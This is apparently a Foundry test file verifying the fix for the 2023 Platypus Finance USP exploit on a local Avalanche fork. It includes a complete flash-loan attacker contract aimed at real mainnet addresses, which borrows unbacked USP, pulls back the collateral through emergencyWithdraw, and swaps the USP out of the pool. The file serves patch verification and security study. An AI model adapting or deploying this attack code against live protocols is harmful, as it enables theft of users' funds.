// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Platypus Finance USP exploit (Feb 2023).
//
// The fix (patch/fix.diff) is the one Platypus shipped in its redeployed MasterPlatypusV4
// implementation (0x6f6fcbcc…): emergencyWithdraw() runs the PlatypusTreasure.isSolvent
// check AFTER the LP has been transferred out and user.amount zeroed, instead of before.
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode. The MasterPlatypus proxy 0xfF6934… delegatecalls into that implementation.
//
// Run offline: _shared/run_poc.sh 2023-02-Platypus_exp --match-path test/Platypus_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IAaveFlashloanSimple {
    function flashLoanSimple(
        address receiverAddress,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IPlatypusPool {
    function deposit(address token, uint256 amount, address to, uint256 deadline) external returns (uint256);
    function withdraw(address token, uint256 liquidity, uint256 minimumAmount, address to, uint256 deadline)
        external
        returns (uint256);
    function swap(
        address fromToken,
        address toToken,
        uint256 fromAmount,
        uint256 minimumToAmount,
        address to,
        uint256 deadline
    ) external returns (uint256, uint256);
}

interface IMasterPlatypusV4 {
    struct UserInfo {
        uint128 amount;
        uint128 factor;
        uint128 rewardDebt;
        uint128 claimablePtp;
    }

    function deposit(uint256 _pid, uint256 _amount) external returns (uint256, uint256[] memory);
    function emergencyWithdraw(uint256 _pid) external;
    function getUserInfo(uint256 _pid, address _user) external view returns (UserInfo memory);
}

interface IPlatypusTreasure {
    struct PositionView {
        uint256 collateralAmount;
        uint256 collateralUSD;
        uint256 borrowLimitUSP;
        uint256 liquidateLimitUSP;
        uint256 debtAmountUSP;
        uint256 debtShare;
        uint256 healthFactor;
        bool liquidable;
    }

    function positionView(address _user, address _token) external view returns (PositionView memory);
    function borrow(address _token, uint256 _borrowAmount) external;
    function repay(address _token, uint256 _repayAmount) external returns (uint256);
}

IERC20Like constant USDC = IERC20Like(0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E);
IERC20Like constant USP = IERC20Like(0xdaCDe03d7Ab4D81fEDdc3a20fAA89aBAc9072CE2);
IERC20Like constant USDC_E = IERC20Like(0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664);
IERC20Like constant USDT = IERC20Like(0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7);
IERC20Like constant USDT_E = IERC20Like(0xc7198437980c041c805A1EDcbA50c1Ce5db95118);
IERC20Like constant BUSD = IERC20Like(0x9C9e5fD8bbc25984B178FdCE6117Defa39d2db39);
IERC20Like constant DAI_E = IERC20Like(0xd586E7F844cEa2F87f50152665BCbc2C279D8d70);
IERC20Like constant LPUSDC = IERC20Like(0xAEf735B1E7EcfAf8209ea46610585817Dc0a2E16);
IPlatypusPool constant POOL = IPlatypusPool(0x66357dCaCe80431aee0A7507e2E361B7e2402370);
IMasterPlatypusV4 constant MASTER = IMasterPlatypusV4(0xfF6934aAC9C94E1C39358D4fDCF70aeca77D0AB0);
IPlatypusTreasure constant TREASURE = IPlatypusTreasure(0x061da45081ACE6ce1622b9787b68aa7033621438);
IAaveFlashloanSimple constant AAVE_V3 = IAaveFlashloanSimple(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
uint256 constant PID_USDC = 4;

/// The DeFiHackLabs attack from test/Platypus_exp.sol (testExploit + executeOperation +
/// swapUSPToOtherToken), moved into its own contract so it can run against both versions.
contract PlatypusAttacker {
    function run() external {
        AAVE_V3.flashLoanSimple(address(this), address(USDC), 44_000_000 * 1e6, new bytes(0), 0);
    }

    function executeOperation(address, uint256 amount, uint256 premium, address, bytes calldata)
        external
        returns (bool)
    {
        USDC.approve(address(AAVE_V3), amount + premium);
        USDC.approve(address(POOL), amount);
        POOL.deposit(address(USDC), amount, address(this), block.timestamp);
        uint256 lpAmount = LPUSDC.balanceOf(address(this));
        LPUSDC.approve(address(MASTER), lpAmount);
        MASTER.deposit(PID_USDC, lpAmount);
        IPlatypusTreasure.PositionView memory position = TREASURE.positionView(address(this), address(LPUSDC));
        TREASURE.borrow(address(LPUSDC), position.borrowLimitUSP);
        MASTER.emergencyWithdraw(PID_USDC);
        LPUSDC.approve(address(POOL), LPUSDC.balanceOf(address(this)));
        POOL.withdraw(address(USDC), LPUSDC.balanceOf(address(this)), 0, address(this), block.timestamp);
        _swapUSPToOtherToken();
        return true;
    }

    function _swapUSPToOtherToken() internal {
        USP.approve(address(POOL), 9_000_000 * 1e18);
        POOL.swap(address(USP), address(USDC), 2_500_000 * 1e18, 0, address(this), block.timestamp);
        POOL.swap(address(USP), address(USDC_E), 2_000_000 * 1e18, 0, address(this), block.timestamp);
        POOL.swap(address(USP), address(USDT), 1_600_000 * 1e18, 0, address(this), block.timestamp);
        POOL.swap(address(USP), address(USDT_E), 1_250_000 * 1e18, 0, address(this), block.timestamp);
        POOL.swap(address(USP), address(BUSD), 700_000 * 1e18, 0, address(this), block.timestamp);
        POOL.swap(address(USP), address(DAI_E), 700_000 * 1e18, 0, address(this), block.timestamp);
    }
}

contract PlatypusPatchTest is Test {
    // MasterPlatypusV4 implementation behind the proxy at the fork block (verified source).
    address constant MASTER_IMPL = 0xc007f27B757A782c833C568f5851Ae1DFE0e6ec7;
    string constant PATCHED_RUNTIME = "patch/runtime/0xc007f27b757a782c833c568f5851ae1dfe0e6ec7.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8551", 26_343_613);
        vm.label(address(MASTER), "MasterPlatypus (proxy)");
        vm.label(MASTER_IMPL, "MasterPlatypusV4 (impl)");
        vm.label(address(TREASURE), "PlatypusTreasure (proxy)");
        vm.label(address(POOL), "Pool");
        vm.label(address(USP), "USP");
        vm.label(address(LPUSDC), "LPUSDC");
    }

    function _applyPatch() internal {
        vm.etch(MASTER_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (PlatypusAttacker) {
        return new PlatypusAttacker{salt: bytes32(uint256(0x504c4154))}();
    }

    /// Stablecoins the attacker holds (drained from the Pool's asset reserves by the USP
    /// dump). 6- and 18-decimal tokens are summed separately to stay exact.
    function _stables(address who) internal view returns (uint256 sixDec, uint256 eighteenDec) {
        sixDec = USDC.balanceOf(who) + USDC_E.balanceOf(who) + USDT.balanceOf(who) + USDT_E.balanceOf(who);
        eighteenDec = BUSD.balanceOf(who) + DAI_E.balanceOf(who);
    }

    /// Control: on the original implementation the attacker leaves with 41.79M USP of debt
    /// backed by zero collateral and ~8.5M of stablecoins drained from the Pool.
    function test_vulnerable_unbackedDebtDrainsPool() public {
        PlatypusAttacker attacker = _deployAttacker();
        uint256 uspSupply0 = USP.totalSupply();
        attacker.run();

        (uint256 six, uint256 e18) = _stables(address(attacker));
        IPlatypusTreasure.PositionView memory pos = TREASURE.positionView(address(attacker), address(LPUSDC));
        emit log_named_decimal_uint("vulnerable: USP minted", USP.totalSupply() - uspSupply0, 18);
        emit log_named_decimal_uint("vulnerable: attacker USP kept", USP.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USP debt", pos.debtAmountUSP, 18);
        emit log_named_decimal_uint("vulnerable: attacker collateral (LP)", pos.collateralAmount, 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC+USDC.e+USDT+USDT.e", six, 6);
        emit log_named_decimal_uint("vulnerable: attacker BUSD+DAI.e", e18, 18);

        assertGt(pos.debtAmountUSP, 41_000_000e18, "41.79M USP of debt");
        assertEq(pos.collateralAmount, 0, "debt is backed by nothing");
        assertGt(USP.balanceOf(address(attacker)), 33_000_000e18, "attacker keeps ~33M USP");
        assertGt(six, 7_000_000e6, "~7.1M of USDC/USDT drained from the Pool");
        assertGt(e18, 1_300_000e18, "~1.38M of BUSD/DAI.e drained from the Pool");
    }

    /// Patched: the same attack reverts in emergencyWithdraw(); no USP is minted and the
    /// Pool keeps its reserves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        PlatypusAttacker attacker = _deployAttacker();
        uint256 uspSupply0 = USP.totalSupply();
        uint256 lpStaked0 = LPUSDC.balanceOf(address(MASTER));

        vm.expectRevert(bytes("remaining amount exceeds collateral factor"));
        attacker.run();

        (uint256 six, uint256 e18) = _stables(address(attacker));
        IPlatypusTreasure.PositionView memory pos = TREASURE.positionView(address(attacker), address(LPUSDC));
        emit log_named_decimal_uint("patched: USP minted", USP.totalSupply() - uspSupply0, 18);
        emit log_named_decimal_uint("patched: attacker USP", USP.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: attacker USP debt", pos.debtAmountUSP, 18);
        emit log_named_decimal_uint("patched: attacker USDC+USDC.e+USDT+USDT.e", six, 6);
        emit log_named_decimal_uint("patched: attacker BUSD+DAI.e", e18, 18);
        assertEq(USP.totalSupply(), uspSupply0, "no USP minted");
        assertEq(USP.balanceOf(address(attacker)), 0, "attacker holds no USP");
        assertEq(pos.debtAmountUSP, 0, "no unbacked debt left in Treasure");
        assertEq(six, 0, "no USDC/USDT drained");
        assertEq(e18, 0, "no BUSD/DAI.e drained");
        assertEq(LPUSDC.balanceOf(address(MASTER)), lpStaked0, "MasterPlatypus LP stake unchanged");
    }

    /// Patched: a staker with no debt can still emergency-withdraw all of its LP.
    function test_patched_emergencyWithdrawWithoutDebt() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 lp = _stake(alice, 100_000e6);

        vm.prank(alice);
        MASTER.emergencyWithdraw(PID_USDC);
        emit log_named_decimal_uint("patched: alice LP back after emergencyWithdraw", LPUSDC.balanceOf(alice), 6);
        assertEq(LPUSDC.balanceOf(alice), lp, "alice gets all of her LP back");
        assertEq(MASTER.getUserInfo(PID_USDC, alice).amount, 0, "stake cleared");
    }

    /// Patched: a borrower cannot pull the collateral while in debt, and can once the debt
    /// is repaid.
    function test_patched_borrowerMustRepayBeforeEmergencyWithdraw() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 lp = _stake(bob, 100_000e6);

        vm.startPrank(bob);
        TREASURE.borrow(address(LPUSDC), 50_000e18);
        assertGt(USP.balanceOf(bob), 0, "borrow still works");

        vm.expectRevert(bytes("remaining amount exceeds collateral factor"));
        MASTER.emergencyWithdraw(PID_USDC);
        assertEq(MASTER.getUserInfo(PID_USDC, bob).amount, lp, "collateral stays staked");

        uint256 debt = TREASURE.positionView(bob, address(LPUSDC)).debtAmountUSP;
        deal(address(USP), bob, debt + 1e18); // cover the borrow fee
        USP.approve(address(TREASURE), type(uint256).max);
        TREASURE.repay(address(LPUSDC), debt + 1e18);
        assertEq(TREASURE.positionView(bob, address(LPUSDC)).debtAmountUSP, 0, "debt repaid");

        MASTER.emergencyWithdraw(PID_USDC);
        vm.stopPrank();
        emit log_named_decimal_uint("patched: bob debt repaid, LP withdrawn", LPUSDC.balanceOf(bob), 6);
        assertEq(LPUSDC.balanceOf(bob), lp, "bob withdraws his LP after repaying");
    }

    function _stake(address user, uint256 usdcAmount) internal returns (uint256 lp) {
        deal(address(USDC), user, usdcAmount);
        vm.startPrank(user);
        USDC.approve(address(POOL), usdcAmount);
        POOL.deposit(address(USDC), usdcAmount, user, block.timestamp);
        lp = LPUSDC.balanceOf(user);
        LPUSDC.approve(address(MASTER), lp);
        MASTER.deposit(PID_USDC, lp);
        vm.stopPrank();
        assertEq(MASTER.getUserInfo(PID_USDC, user).amount, lp, "staked");
    }
}
